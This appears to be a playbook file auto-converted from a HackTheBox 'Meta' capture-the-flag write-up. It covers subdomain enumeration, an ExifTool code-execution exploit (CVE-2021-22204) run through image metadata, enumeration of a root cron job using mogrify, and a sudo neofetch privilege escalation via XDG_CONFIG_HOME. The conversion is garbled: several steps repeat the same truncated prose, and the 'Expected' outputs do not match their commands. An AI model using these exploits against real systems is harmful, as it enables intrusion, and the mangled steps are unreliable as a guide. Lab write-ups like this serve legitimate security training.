---
id: challenge-meta-a2925e
name: Meta
description: Welcome to my another writeup! In this HackTheBox Meta machine, you'll learn: Enumerating subdomain, exploiting ExifTool's arbitrary code execution vulnerability (CVE-2021-22204), privilege escalation via exploiting ImageMagick command injection (CVE-2020-29599), misconfigurated Sudo permission, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [meta, file_upload, unknown]
tools: [nmap, gobuster, ffuf, dirb, wget, socat, python, file, exiftool, nslookup]
artifacts: [.jpg]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-fc08ea06047d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Meta

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-fc08ea06047d.json` (`TECH-75F1C2EEEFCD054B`)
**Source validation:** `imported`

## When to use

- Meta
- file_upload
- Unknown

## Steps

### 1. Service Enumeration

Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 2 ports are opened:

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:48:34(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:48:36(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:48:54(HKT)] └> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN scanning/rustscan.txt [...] Open {target_ip}:22 Open {target_ip}:80 [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0) | ssh-hostkey: | 2048 12:81:17:5a:5a:c9:c6:00:db:f0:ed:93:64:fd:1e:08 (RSA) | ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCiNHVBq9XNN5eXFkQosElagVm6qkXg6Iryueb

### 2. HTTP on TCP port 80

Adding a new host to /etc/hosts, which obtained from nmap's script scan (-sC) result's http-title: Home page: In the home page, we can see there's a new product "MetaView" is already in testing phase... Found users in "Our Team" section: Those users maybe useful for brute forcing in like SSH. Also, Thomas S. is a PHP developer, which means this website is written in PHP? We can also perform content discovery via tools like gobuster to discover hidden directories and files: But nothing useful...

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:51:03(HKT)]
└> echo "$RHOSTS artcorp.htb" | sudo tee -a /etc/hosts
{target_ip} artcorp.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:51:49(HKT)] └> gobuster dir -u http://artcorp.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40 [...] /index.html (Status: 200) [Size: 4427] /.htaccess (Status: 403) [Size: 199] /. (Status: 200) [Size: 4427] [...] ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:53:22(HKT)] └> gobuster dir -u http://artcorp.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 [...] /asset

### 3. HTTP on TCP port 80 (command 2)

Adding a new host to /etc/hosts, which obtained from nmap's script scan (-sC) result's http-title: Home page: In the home page, we can see there's a new product "MetaView" is already in testing phase... Found users in "Our Team" section: Those users maybe useful for brute forcing in like SSH. Also, Thomas S. is a PHP developer, which means this website is written in PHP? We can also perform content discovery via tools like gobuster to discover hidden directories and files: But nothing useful...

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:57:40(HKT)]
└> sudo nano /etc/hosts
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:57:53(HKT)]
└> tail -n 1 /etc/hosts
{target_ip} artcorp.htb dev01.artcorp.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:51:49(HKT)] └> gobuster dir -u http://artcorp.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40 [...] /index.html (Status: 200) [Size: 4427] /.htaccess (Status: 403) [Size: 199] /. (Status: 200) [Size: 4427] [...] ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|14:53:22(HKT)] └> gobuster dir -u http://artcorp.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 [...] /asset

### 4. Initial Foothold

Whenever I deal with a file upload functionality, I always look for arbitrary file upload. In this case however, we couldn't find the uploaded image. So, maybe we can inject PHP code in the metadata's comment? Or OS command injection? Based on my experience, the web application is very likely using exiftool to read the uploaded image's metadata. Maybe, we could try to inject PHP code in the metadata's comment: Then upload it: View source page: Nope... That doesn't work. After Googling "file uplo

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|15:04:45(HKT)]
└> exiftool -Comment="" ~/Downloads/rickroll.jpg
    1 image files updated
```

### 5. Initial Foothold (command 2)

Whenever I deal with a file upload functionality, I always look for arbitrary file upload. In this case however, we couldn't find the uploaded image. So, maybe we can inject PHP code in the metadata's comment? Or OS command injection? Based on my experience, the web application is very likely using exiftool to read the uploaded image's metadata. Maybe, we could try to inject PHP code in the metadata's comment: Then upload it: View source page: Nope... That doesn't work. After Googling "file uplo Documented artifact: Comment :

### 6. Initial Foothold (command 3)

Whenever I deal with a file upload functionality, I always look for arbitrary file upload. In this case however, we couldn't find the uploaded image. So, maybe we can inject PHP code in the metadata's comment? Or OS command injection? Based on my experience, the web application is very likely using exiftool to read the uploaded image's metadata. Maybe, we could try to inject PHP code in the metadata's comment: Then upload it: View source page: Nope... That doesn't work. After Googling "file uplo

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Meta)-[2023.08.16|15:20:09(HKT)]
└> exiftool -config /opt/JPEG_RCE/eval.config ~/Downloads/rickroll.jpg -eval='system("id")'
    1 image files updated
```

### 7. www-data to thomas

After gaining initial foothold on a target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Find system users: System user: thomas SUID binaries: All default SUID binaries... Listening ports: Only has port 22 and 80 opened, which is already discovered in Rustscan. Found convert_images directory in /var/www/dev01.artcorp.htb/: And a Bash script in /usr/local/bin/: /usr/local/bin/convert_images.sh: Monitoring processes via pspy: Looks like every minute, there'

```bash
www-data@meta:/var/www/dev01.artcorp.htb/metaview$ find / -perm -4000 2>/dev/null
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/su
/usr/bin/fusermount
/usr/bin/mount
/usr/bin/chfn
/usr/bin/sudo
/usr/lib/eject/dmcrypt-get-device
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
```

**Expected:** www-data@meta:/var/www/dev01.artcorp.htb/metaview$ awk -F':' '{ if ($3 >= 1000 && $3 <= 60000) { print $1 } }' /etc/passwd thomas www-data@meta:/var/www/dev01.artcorp.htb/metaview$ ls -lah /home total 12K drwxr-xr-x 3 root root 4.0K Aug 29 2021 . drwxr-xr-x 18 root root 4.0K Aug 29 2021 .. drwxr-xr-x 4 thomas thomas 4.0K Jan 17 2022 thomas ... www-data@meta:/var/www/dev01.artcorp.htb/metaview$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 0

### 8. www-data to thomas (command 2)

After gaining initial foothold on a target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Find system users: System user: thomas SUID binaries: All default SUID binaries... Listening ports: Only has port 22 and 80 opened, which is already discovered in Rustscan. Found convert_images directory in /var/www/dev01.artcorp.htb/: And a Bash script in /usr/local/bin/: /usr/local/bin/convert_images.sh: Monitoring processes via pspy: Looks like every minute, there'

```bash
www-data@meta:/var/www/dev01.artcorp.htb/metaview$ ls -lah /usr/local/bin/convert_images.sh
-rwxr-xr-x 1 root root 126 Jan  3  2022 /usr/local/bin/convert_images.sh
```

**Expected:** www-data@meta:/var/www/dev01.artcorp.htb/metaview$ awk -F':' '{ if ($3 >= 1000 && $3 <= 60000) { print $1 } }' /etc/passwd thomas www-data@meta:/var/www/dev01.artcorp.htb/metaview$ ls -lah /home total 12K drwxr-xr-x 3 root root 4.0K Aug 29 2021 . drwxr-xr-x 18 root root 4.0K Aug 29 2021 .. drwxr-xr-x 4 thomas thomas 4.0K Jan 17 2022 thomas ... www-data@meta:/var/www/dev01.artcorp.htb/metaview$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 0

### 9. www-data to thomas (command 3)

After gaining initial foothold on a target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Find system users: System user: thomas SUID binaries: All default SUID binaries... Listening ports: Only has port 22 and 80 opened, which is already discovered in Rustscan. Found convert_images directory in /var/www/dev01.artcorp.htb/: And a Bash script in /usr/local/bin/: /usr/local/bin/convert_images.sh: Monitoring processes via pspy: Looks like every minute, there'

```bash
#!/bin/bash
cd /var/www/dev01.artcorp.htb/convert_images/ && /usr/local/bin/mogrify -format png *.* 2>/dev/null
pkill mogrify
```

**Expected:** www-data@meta:/var/www/dev01.artcorp.htb/metaview$ awk -F':' '{ if ($3 >= 1000 && $3 <= 60000) { print $1 } }' /etc/passwd thomas www-data@meta:/var/www/dev01.artcorp.htb/metaview$ ls -lah /home total 12K drwxr-xr-x 3 root root 4.0K Aug 29 2021 . drwxr-xr-x 18 root root 4.0K Aug 29 2021 .. drwxr-xr-x 4 thomas thomas 4.0K Jan 17 2022 thomas ... www-data@meta:/var/www/dev01.artcorp.htb/metaview$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 0

### 10. thomas to root

Sudo permission: In here, we see that our user thomas can run /usr/bin/neofetch as root without password! However, we can't provide any arguments, because the command is only restricted to /usr/bin/neofetch "". By taking a closer look at the Sudo permission, I noticed one thing stands out: What's that env_keep+=XDG_CONFIG_HOME?? When the Sudo command is being ran, it'll keep the environment variable XDG_CONFIG_HOME to the Sudo command! And what's that environment variable XDG_CONFIG_HOME? There

```bash
thomas@meta:~$ sudo -l
Matching Defaults entries for thomas on meta:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    env_keep+=XDG_CONFIG_HOME

User thomas may run the following commands on meta:
    (root) NOPASSWD: /usr/bin/neofetch \"\"
```

**Expected:** thomas@meta:~$ sudo -l Matching Defaults entries for thomas on meta: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, env_keep+=XDG_CONFIG_HOME [...] ... thomas@meta:~$ ls -lah total 36K drwxr-xr-x 5 thomas thomas 4.0K Aug 16 05:35 . drwxr-xr-x 3 root root 4.0K Aug 29 2021 .. lrwxrwxrwx 1 root root 9 Aug 29 2021 .bash_history -> /dev/null -rw-r--r-- 1 thomas thomas 220 Aug 29 2021 .bash_logout -rw-r--r-- 1 thomas thomas 3.5K Aug 29 2021 .bas

### 11. thomas to root (command 2)

Sudo permission: In here, we see that our user thomas can run /usr/bin/neofetch as root without password! However, we can't provide any arguments, because the command is only restricted to /usr/bin/neofetch "". By taking a closer look at the Sudo permission, I noticed one thing stands out: What's that env_keep+=XDG_CONFIG_HOME?? When the Sudo command is being ran, it'll keep the environment variable XDG_CONFIG_HOME to the Sudo command! And what's that environment variable XDG_CONFIG_HOME? There

```bash
thomas@meta:~$ sudo /usr/bin/neofetch
       _,met$$$$$gg.          root@meta
    ,g$$$$$$$$$$$$$$$P.       ---------
  ,g$$P"     """Y$$.".        OS: Debian GNU/Linux 10 (buster) x86_64
 ,$$P'              `$$$.     Host: VMware Virtual Platform None
',$$P       ,ggs.     `$$b:   Kernel: 4.19.0-17-amd64
`d$$'     ,$P"'   .    $$$    Uptime: 2 hours, 42 mins
 $$P      d$'     ,    $$P    Packages: 495 (dpkg)
 $$:      $$.   -    ,d$$'    Shell: bash 5.0.3
 $$;      Y$b._   _,d$P'      Terminal: socat
 Y$$.    `.`"Y$$$$P"'         CPU: AMD EPYC 7302P 16- (2) @ 2.994GHz
 `$$b      "-.__              GPU: VMware SVGA II Adapter
  `Y$$                        Memory: 153MiB / 1994MiB
   `Y$$.
     `$$b.
       `Y$$b.
          `"Y$b._
              `"""
```

**Expected:** thomas@meta:~$ sudo -l Matching Defaults entries for thomas on meta: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, env_keep+=XDG_CONFIG_HOME [...] ... thomas@meta:~$ ls -lah total 36K drwxr-xr-x 5 thomas thomas 4.0K Aug 16 05:35 . drwxr-xr-x 3 root root 4.0K Aug 29 2021 .. lrwxrwxrwx 1 root root 9 Aug 29 2021 .bash_history -> /dev/null -rw-r--r-- 1 thomas thomas 220 Aug 29 2021 .bash_logout -rw-r--r-- 1 thomas thomas 3.5K Aug 29 2021 .bas

### 12. thomas to root (command 3)

Sudo permission: In here, we see that our user thomas can run /usr/bin/neofetch as root without password! However, we can't provide any arguments, because the command is only restricted to /usr/bin/neofetch "". By taking a closer look at the Sudo permission, I noticed one thing stands out: What's that env_keep+=XDG_CONFIG_HOME?? When the Sudo command is being ran, it'll keep the environment variable XDG_CONFIG_HOME to the Sudo command! And what's that environment variable XDG_CONFIG_HOME? There

```bash
thomas@meta:~$ export XDG_CONFIG_HOME="$HOME/.config"
```

**Expected:** thomas@meta:~$ sudo -l Matching Defaults entries for thomas on meta: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, env_keep+=XDG_CONFIG_HOME [...] ... thomas@meta:~$ ls -lah total 36K drwxr-xr-x 5 thomas thomas 4.0K Aug 16 05:35 . drwxr-xr-x 3 root root 4.0K Aug 29 2021 .. lrwxrwxrwx 1 root root 9 Aug 29 2021 .bash_history -> /dev/null -rw-r--r-- 1 thomas thomas 220 Aug 29 2021 .bash_logout -rw-r--r-- 1 thomas thomas 3.5K Aug 29 2021 .bas

## Placeholders to review

`HKT`, `RHOSTS`, `LHOST`, `JPEG_RCE`, `XDG_CONFIG_HOME`, `NOPASSWD`, `GNU`, `AMD`, `EPYC`, `GPU`, `SVGA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
